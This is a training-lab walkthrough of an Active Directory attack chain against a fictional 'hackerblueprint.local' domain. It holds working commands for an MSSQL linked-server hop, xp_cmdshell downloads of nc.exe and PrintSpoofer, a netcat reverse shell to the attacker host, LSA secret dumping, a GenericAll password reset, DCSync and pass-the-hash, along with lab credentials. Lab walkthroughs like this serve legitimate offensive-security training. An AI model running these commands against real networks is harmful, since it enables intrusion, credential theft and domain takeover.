# Chain 15: Overwrite

> Hop a SQL linked server to SYSTEM on one client, then chain LSA secrets and an ACL reset through both clients into a DCSync.

**Tags:** MSSQL Linked Servers, xp_cmdshell, SeImpersonatePrivilege, PrintSpoofer, LSA Secrets Dump, BloodHound, GenericAll Abuse, Password Reset, DCSync, Pass-the-Hash

**Domain:** `hackerblueprint.local` · **Machines:** DC01 (`10.0.2.9`), CLIENT-1, CLIENT-2
**Starting credential:** `j.powell : Autumn2024$`

> [!note] Setup
> Make sure you have completed the steps in **AD Chain 15 – Setup & Downloads** before starting. Replace `<CLIENT-1>`, `<CLIENT-2>` and `<kali-ip>` with your own DHCP leases; DC01 is `10.0.2.9`.

---

## Attack Flow (overview)

- **Step 0.** Host discovery with `j.powell`.
- **Step 1.** CLIENT-1 runs SQL Server and its linked server `CL2SQL` reaches CLIENT-2 as sysadmin.
- **Step 2.** `xp_cmdshell` and PrintSpoofer turn that into SYSTEM on CLIENT-2. Add `j.powell` to local Administrators and read the CLIENT-2 proof.
- **Step 3.** LSA secrets on CLIENT-2 give `d.mercer`.
- **Step 4.** `d.mercer` has GenericAll on `m.flores`. Reset `m.flores` and use the new credential to read the CLIENT-1 proof.
- **Step 5.** LSA secrets on CLIENT-1 give `svc.adsync`.
- **Step 6.** DCSync gives the Administrator hash and Domain Admin on DC01.

---

## Attack Chain

### Step 0: Host Discovery

The lab is `10.0.2.0/24`. Sweep SMB with the starting credential.

**Kali**
```
netexec smb 10.0.2.0/24 -u j.powell -p 'Autumn2024$'
```

Three hosts answer and the credential is valid on all of them. No host reports `(Pwn3d!)`, so `j.powell` is a plain domain user for now.

Put the DC and client addresses in a file named `ips`, one address per line. Reuse that file for credential checks.

```
netexec smb ips -u j.powell -p 'Autumn2024$'
```

---

### Step 1: SQL Server Linked Server

CLIENT-1 runs SQL Server. Connect as `j.powell` and enumerate the linked servers.

**Kali**
```
impacket-mssqlclient hackerblueprint.local/j.powell:'Autumn2024$'@<CLIENT-1> -windows-auth
enum_links
```

`enum_links` lists the linked servers: `CL2SQL` points at CLIENT-2. `ARCHIVE`, `CLIENT-1` and `SELFRPT` are also listed.

Switch to `CL2SQL`. The prompt changes to `linksvc`, which is sysadmin on CLIENT-2, so `xp_cmdshell` is available straight away.

```
use_link CL2SQL
select system_user
```

`select system_user` on the far side returns `linksvc`.

> **Tip:** The remote side of the link is the only place you are a sysadmin — the loopback `SELFRPT` link runs on CLIENT-1's instance where `j.powell` is not sysadmin (see Rabbit Holes).

---

### Step 2: xp_cmdshell → SYSTEM on CLIENT-2

Enable `xp_cmdshell` and confirm code execution and the service account's privileges.

**Kali (mssqlclient → CL2SQL)**
```
enable_xp_cmdshell
xp_cmdshell whoami
xp_cmdshell "whoami /all"
```

Commands run as `hackerblueprint\svc.datasync`, the SQL service account on CLIENT-2. In the privileges section, `SeImpersonatePrivilege` is Enabled.

Stage the payloads on Kali and serve them over HTTP. Run this in a Kali terminal and keep it open.

**Kali**
```
cp /usr/share/windows-binaries/nc.exe .
cp /opt/tools/privesc/PrintSpoofer64.exe .
python3 -m http.server 80
```

In a second Kali terminal, catch the reverse shell.

```
rlwrap nc -lvnp 444
```

Back in the SQL session, pull the tools onto CLIENT-2 and start the reverse shell.

**Kali (mssqlclient → CL2SQL)**
```
xp_cmdshell "powershell.exe -c wget http://<kali-ip>/nc.exe -o C:\Windows\Tasks\nc.exe"
xp_cmdshell "powershell.exe -c wget http://<kali-ip>/PrintSpoofer64.exe -o C:\Windows\Tasks\PrintSpoofer64.exe"
xp_cmdshell "C:\Windows\Tasks\nc.exe <kali-ip> 444 -e cmd.exe"
```

The SQL prompt waits while nc runs. The listener catches a `cmd.exe` shell as `svc.datasync`. In that shell, run PrintSpoofer.

**CLIENT-2 (nc shell as svc.datasync)**
```
C:\Windows\Tasks\PrintSpoofer64.exe -i -c cmd.exe
whoami
```

PrintSpoofer finds `SeImpersonatePrivilege`, opens the named pipe and calls `CreateProcessAsUser()`. The new `cmd.exe` returns `nt authority\system`.

Add `j.powell` to the local Administrators group so CLIENT-2 can be reached over SMB with the starting credential.

**CLIENT-2 (SYSTEM shell)**
```
net localgroup administrators j.powell /add
```

The add command returns "The command completed successfully."

**Kali**
```
netexec smb ips -u j.powell -p 'Autumn2024$'
```

CLIENT-2 now reports `(Pwn3d!)` for `j.powell`. Read the CLIENT-2 proof from an interactive shell.

```
impacket-psexec hackerblueprint.local/j.powell:'Autumn2024$'@<CLIENT-2>
type C:\Users\Administrator\Desktop\proof.txt
```

**Result:** SYSTEM on CLIENT-2, `j.powell` is a local administrator, and the CLIENT-2 flag prints.

> **Tip:** Run PrintSpoofer from the interactive nc shell, **not** directly from `xp_cmdshell`. `xp_cmdshell` gives a network logon, and PrintSpoofer fails there with "Access is denied."

---

### Step 3: LSA Secrets on CLIENT-2

With local admin on CLIENT-2, dump LSA secrets across the `ips` list as `j.powell`. CLIENT-2 returns the domain credential for `d.mercer`.

**Kali**
```
netexec smb ips -u j.powell -p 'Autumn2024$' --lsa
```

The sweep surfaces the LSA secret `d.mercer : Helpdesk2024!`.

> **Tip:** The full LSA dump is long. Read the `d.mercer` line — it is the only secret you need from CLIENT-2.

---

### Step 4: d.mercer → m.flores

Collect the graph as `d.mercer` and inspect `m.flores`. The edge is **GenericAll**: `d.mercer` can reset that account's password.

**Kali**
```
netexec ldap 10.0.2.9 -u d.mercer -p 'Helpdesk2024!' --bloodhound -c All --dns-server 10.0.2.9
cp /root/.nxc/logs/*_bloodhound.zip /tmp
```

Start BloodHound CE on Kali. It uses port 8080, so move Burp to 8081 or close it first if you have it running. Run these commands from the directory where you want the compose file.

```
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker-compose pull && docker-compose up -d
```

Read the generated admin password from the container log.

```
docker-compose logs bloodhound | grep -i 'Initial Password'
```

Open `http://localhost:8080`, log in as admin with that password, and upload `/tmp/*_bloodhound.zip`. Select `d.mercer` and choose **Add to Owned**. In the Cypher tab, open **Shortest paths from Owned objects**, or open `d.mercer`'s **Outbound Object Control**. The graph shows the GenericAll edge to `m.flores`. (The GPO branches are rabbit holes; the GenericAll edge is the real path.)

Reset `m.flores`'s password through the GenericAll right with Samba's net tool.

```
net rpc password m.flores 'newP@ssword2022' -U hackerblueprint.local/d.mercer%'Helpdesk2024!' -S 10.0.2.9
```

Confirm the new credential works on both clients.

```
netexec smb ips -u m.flores -p 'newP@ssword2022' -d hackerblueprint.local
```

The reset succeeds and both clients report `(Pwn3d!)` in the sweep, so `m.flores` is a local administrator on CLIENT-1 and CLIENT-2.

Read the CLIENT-1 proof from an interactive shell.

```
impacket-psexec hackerblueprint.local/m.flores:'newP@ssword2022'@<CLIENT-1>
type C:\Users\Administrator\Desktop\proof.txt
```

**Result:** `d.mercer` resets `m.flores`, and `m.flores` reads the CLIENT-1 flag.

> **Tip:** Do not put the account name in the new password. AD complexity rejects a password containing `Flores` or `m.flores` and returns `NT_STATUS_PASSWORD_RESTRICTION`, which reads like a policy problem but is not.

---

### Step 5: LSA Secrets on CLIENT-1

With local admin on CLIENT-1, dump LSA secrets across the `ips` list as `m.flores`. The ADSyncAgent service stores `svc.adsync`'s password in cleartext.

**Kali**
```
netexec smb ips -u m.flores -p 'newP@ssword2022' -d hackerblueprint.local --lsa
```

The sweep surfaces the ADSyncAgent secret `svc.adsync : DirSync#Win2024`.

> **Tip:** The full LSA dump is long. Read the `svc.adsync` line.

---

### Step 6: DCSync and Domain Admin

`svc.adsync` holds DS-Replication rights. DCSync the Administrator hash.

**Kali**
```
impacket-secretsdump 'hackerblueprint.local/svc.adsync:DirSync#Win2024@10.0.2.9'
```

The expected `rpc_s_access_denied` line appears first, then the Administrator NTLM hash.

Pass the hash to DC01 and read the domain proof.

```
impacket-psexec -hashes :c0ced2de918b4a7c1b9f4efd225dd503 hackerblueprint.local/Administrator@10.0.2.9
```

The pass-the-hash shell runs as SYSTEM on DC01, prints the domain flag, and compromises the domain. **Domain compromised.**

---

## Rabbit Holes

The graph and the shares contain dead ends. None of them lead anywhere. Recognizing why each one fails is part of the exercise.

| Rabbit hole (step) | Why it fails |
|--------------------|--------------|
| CLIENT-1 linked server `[CLIENT-1]` (1) | The hyphen in the name breaks the `use_link` syntax unless the name is bracketed. Hopping to CLIENT-1 gives no more than the local login you already have. |
| `xp_dirtree` NTLM capture (1) | You can coerce the SQL service account into authenticating to a UNC and capture its NetNTLMv2 hash, but the password never cracks. The linked server is the way in. |
| `xp_cmdshell` on CLIENT-1 itself (1) | Points back at CLIENT-1 and authenticates as a low-privileged login, so hopping it gives you no more than you already have. |
| PrintSpoofer directly from `xp_cmdshell` (2) | `xp_cmdshell` gives a network logon token, so PrintSpoofer fails with "Access is denied." Run it from the interactive nc shell instead. |
| `[SELFRPT]` loopback linked server (2) | Enabled on CLIENT-1's instance, but `j.powell` is not a sysadmin there, so you are denied. The remote side of the link is the only place you are a sysadmin. |
| `svc.mssql` / `svc.datasync` "Kerberoast" (2) | They look roastable, but no SPN is registered on either, so there is no TGS to request and nothing to crack. |
| `[ARCHIVE]` linked server (1) | Points at a `CLIENT-1\SQLEXPRESS` instance that does not exist, so every query errors. |
| "Security Settings" GPO (4) | `d.mercer` can read it but not edit it, so there is nothing to weaponize. |
| "Legacy Mapping" GPO (4) | `d.mercer` can edit it, but its link is disabled, so a task written to it never applies to any machine. |
| ReportHub 2.3.1 on CLIENT-1:8083 (0) | searchsploit matches the banner, but the build is patched, so the public exploit does nothing. |
| Account lockout on brute force (0) | Spraying the SQL logins or domain users trips lockout; every credential you need is recovered, not guessed. |
| `\\CLIENT-1\Backups` `.bak` share (1) | Readable, but the `.bak` is an inert app export with no credentials and no SQL logins inside. |
| "Quarantine Policy" GPO (4) | `d.mercer` can edit it, but it is linked to an empty OU, so it reaches no machine. |
| `j.powell` GenericWrite on `FILE02$` (4) | FILE02$ is a stale, disabled computer and MachineAccountQuota is 0, so there is no RBCD or shadow-credential path. |
| `svc.print` noise service (2) | A disabled service on a client with no exposed credential and no start right granted anywhere. |

---

## Key Techniques Used
- SMB subnet sweep for host discovery
- MSSQL linked-server enumeration and hopping (`impacket-mssqlclient`, `enum_links`, `use_link`)
- `xp_cmdshell` code execution as the SQL service account
- SeImpersonatePrivilege abuse via PrintSpoofer (named-pipe → `CreateProcessAsUser`)
- Local admin promotion for SMB access + PsExec interactive shells
- LSA secrets dumping across hosts (`netexec --lsa`) for cached service credentials
- BloodHound GenericAll edge discovery
- GenericAll password reset (`net rpc password`)
- DCSync for the Administrator hash (`impacket-secretsdump`)
- Pass-the-hash to the DC (`impacket-psexec`)

## Credentials Collected

| Account | Password/Hash | Source |
|---------|--------------|--------|
| j.powell | Autumn2024$ | Starting credentials |
| d.mercer | Helpdesk2024! | CLIENT-2 LSA secrets |
| m.flores | newP@ssword2022 | GenericAll password reset (d.mercer) |
| svc.adsync | DirSync#Win2024 | CLIENT-1 LSA secrets (ADSyncAgent) |
| Administrator | `c0ced2de918b4a7c1b9f4efd225dd503` (NTLM) | DCSync as svc.adsync |

---

## Source

![](../Attachments/chain15.pdf)
